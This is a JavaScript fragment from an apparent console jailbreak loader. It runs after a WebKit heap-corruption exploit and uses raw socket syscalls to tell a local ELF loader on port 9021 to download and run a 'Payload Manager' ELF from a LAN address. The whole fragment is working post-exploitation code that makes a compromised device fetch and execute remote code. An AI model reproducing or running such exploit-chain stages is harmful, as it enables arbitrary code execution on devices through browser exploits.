// Post-jailbreak handoff (LNK Loader v1.1): after the FontRanges WebKit
// exploit the JS heap is corrupted for arbitrary R/W — browser fetch() would
// allocate on that heap and crash the console. Use native BSD socket syscalls
// (send_network from userland.js) instead: GET ?uri= to elfldr on 9021.
const PLDMGR_URI = 'http://192.168.178.59:8000/pldmgr-ng_v0.7.8.elf';

async function post_jailbreak_handoff() {
  logger.info('Waiting for elfldr, then requesting Payload Manager via URI handoff...');

  const handoffPath = '/?uri=' + encodeURIComponent(PLDMGR_URI) + '&t=' + Date.now();
  const httpRequest = 'GET ' + handoffPath + ' HTTP/1.0\r\nHost: 127.0.0.1:9021\r\nConnection: close\r\n\r\n';

  let success = false;
  for (let attempt = 0; attempt < 120 && !success; attempt++) {
    await new Promise((resolve) => setTimeout(resolve, 1000));
    try {
      send_network('127.0.0.1', 9021, SOCK_STREAM, httpRequest);
      success = true;
    } catch (error) {
      logger.info('elfldr not up yet (' + (attempt + 1) + '/120)...');
    }
  }

  if (!success) throw new Error('elfldr handoff failed: not reachable after 120s');
  logger.info('Payload Manager requested via elfldr URI handoff: ' + PLDMGR_URI);
}
